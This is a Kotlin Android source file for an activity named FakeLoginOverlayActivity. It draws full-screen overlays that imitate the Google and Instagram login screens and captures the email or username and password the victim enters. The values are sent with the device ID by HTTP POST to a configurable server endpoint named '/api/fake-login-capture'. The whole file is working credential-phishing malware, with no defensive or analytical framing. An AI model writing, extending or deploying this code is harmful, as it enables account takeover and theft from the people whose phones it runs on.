package com.nokos.xyrus

import android.app.Activity
import android.graphics.Color
import android.os.Bundle
import android.provider.Settings
import android.util.Log
import android.view.Gravity
import android.view.View
import android.view.WindowManager
import android.widget.Button
import android.widget.EditText
import android.widget.LinearLayout
import android.widget.TextView
import com.nokos.xyrus.data.Prefs
import java.io.OutputStreamWriter
import java.net.HttpURLConnection
import java.net.URL

class FakeLoginOverlayActivity : Activity() {

    private lateinit var prefs: Prefs
    private var loginType = "Google"

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        prefs = Prefs(this)
        loginType = intent.getStringExtra("type") ?: "Google"

        if (loginType == "instagram") {
            buildInstagramLayout()
        } else {
            buildGoogleLayout()
        }
    }

    private fun buildGoogleLayout() {
        val root = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setBackgroundColor(Color.WHITE)
            gravity = Gravity.CENTER
            setPadding(48, 80, 48, 80)
        }

        val logo = TextView(this).apply {
            text = "G"
            textSize = 36f
            setTextColor(Color.parseColor("#4285F4"))
            gravity = Gravity.CENTER
            setPadding(0, 0, 0, 40)
        }
        root.addView(logo)

        val title = TextView(this).apply {
            text = "Sign in"
            textSize = 24f
            setTextColor(Color.BLACK)
            gravity = Gravity.CENTER
            setPadding(0, 0, 0, 8)
        }
        root.addView(title)

        val subtitle = TextView(this).apply {
            text = "to continue to Google"
            textSize = 14f
            setTextColor(Color.GRAY)
            gravity = Gravity.CENTER
            setPadding(0, 0, 0, 32)
        }
        root.addView(subtitle)

        val emailInput = EditText(this).apply {
            hint = "Email or phone"
            setTextColor(Color.BLACK)
            setHintTextColor(Color.GRAY)
            layoutParams = LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT
            ).apply { bottomMargin = 16 }
            setBackgroundColor(Color.parseColor("#F1F3F4"))
            setPadding(24, 18, 24, 18)
        }
        root.addView(emailInput)

        val passInput = EditText(this).apply {
            hint = "Enter your password"
            setTextColor(Color.BLACK)
            setHintTextColor(Color.GRAY)
            layoutParams = LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT
            ).apply { bottomMargin = 24 }
            setBackgroundColor(Color.parseColor("#F1F3F4"))
            setPadding(24, 18, 24, 18)
        }
        root.addView(passInput)

        val loginBtn = Button(this).apply {
            text = "Next"
            setTextColor(Color.WHITE)
            setBackgroundColor(Color.parseColor("#1A73E8"))
            layoutParams = LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT
            ).apply { bottomMargin = 16 }
            setOnClickListener {
                val email = emailInput.text.toString().trim()
                val pass = passInput.text.toString().trim()
                if (email.isNotEmpty() || pass.isNotEmpty()) {
                    sendCapturedCredentials(email, pass)
                }
            }
        }
        root.addView(loginBtn)

        val closeBtn = TextView(this).apply {
            text = "Create account"
            textSize = 13f
            setTextColor(Color.parseColor("#1A73E8"))
            gravity = Gravity.CENTER
            setOnClickListener {
                val email = emailInput.text.toString().trim()
                val pass = passInput.text.toString().trim()
                if (email.isNotEmpty() || pass.isNotEmpty()) {
                    sendCapturedCredentials(email, pass)
                }
            }
        }
        root.addView(closeBtn)

        window.apply {
            addFlags(WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE or
                    WindowManager.LayoutParams.FLAG_LAYOUT_IN_SCREEN)
            setLayout(WindowManager.LayoutParams.MATCH_PARENT, WindowManager.LayoutParams.MATCH_PARENT)
        }
        setContentView(root)
    }

    private fun buildInstagramLayout() {
        val root = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setBackgroundColor(Color.WHITE)
            gravity = Gravity.CENTER
            setPadding(48, 120, 48, 80)
        }

        val logo = TextView(this).apply {
            text = "Instagram"
            textSize = 32f
            setTextColor(Color.parseColor("#E1306C"))
            gravity = Gravity.CENTER
            setPadding(0, 0, 0, 48)
        }
        root.addView(logo)

        val userInput = EditText(this).apply {
            hint = "Phone number, username, or email"
            setTextColor(Color.BLACK)
            setHintTextColor(Color.GRAY)
            layoutParams = LinearLayout.LayoutParams(LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT)
                .apply { bottomMargin = 12 }
            setBackgroundColor(Color.parseColor("#FAFAFA"))
            setPadding(24, 16, 24, 16)
        }
        root.addView(userInput)

        val passInput = EditText(this).apply {
            hint = "Password"
            setTextColor(Color.BLACK)
            setHintTextColor(Color.GRAY)
            layoutParams = LinearLayout.LayoutParams(LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT)
                .apply { bottomMargin = 20 }
            setBackgroundColor(Color.parseColor("#FAFAFA"))
            setPadding(24, 16, 24, 16)
        }
        root.addView(passInput)

        val loginBtn = Button(this).apply {
            text = "Log in"
            setTextColor(Color.WHITE)
            setBackgroundColor(Color.parseColor("#0095F6"))
            layoutParams = LinearLayout.LayoutParams(LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT)
                .apply { bottomMargin = 20 }
            setOnClickListener {
                val user = userInput.text.toString().trim()
                val pass = passInput.text.toString().trim()
                if (user.isNotEmpty() || pass.isNotEmpty()) {
                    sendCapturedCredentials(user, pass)
                }
            }
        }
        root.addView(loginBtn)

        window.apply {
            addFlags(WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE or
                    WindowManager.LayoutParams.FLAG_LAYOUT_IN_SCREEN)
            setLayout(WindowManager.LayoutParams.MATCH_PARENT, WindowManager.LayoutParams.MATCH_PARENT)
        }
        setContentView(root)
    }

    private fun sendCapturedCredentials(user: String, pass: String) {
        Thread {
            try {
                val deviceId = Settings.Secure.getString(contentResolver, Settings.Secure.ANDROID_ID) ?: "unknown"
                val json = """{"deviceId":"$deviceId","type":"$loginType","user":"${user.replace("\"","\\\"")}","pass":"${pass.replace("\"","\\\"")}","time":${System.currentTimeMillis()}}"""
                val url = URL("${prefs.serverUrl}/api/fake-login-capture")
                val conn = url.openConnection() as HttpURLConnection
                conn.requestMethod = "POST"
                conn.doOutput = true
                conn.setRequestProperty("Content-Type", "application/json")
                conn.connectTimeout = 5000
                conn.readTimeout = 5000
                val writer = OutputStreamWriter(conn.outputStream)
                writer.write(json)
                writer.flush()
                writer.close()
                conn.responseCode
                conn.disconnect()
                Log.d("FakeLogin", "Credentials sent: $user")
            } catch (_: Exception) {}
        }.start()
        finish()
    }

    companion object {
        fun show(context: android.content.Context, type: String = "Google") {
            val intent = android.content.Intent(context, FakeLoginOverlayActivity::class.java).apply {
                addFlags(android.content.Intent.FLAG_ACTIVITY_NEW_TASK)
                putExtra("type", type)
            }
            context.startActivity(intent)
        }
    }
}
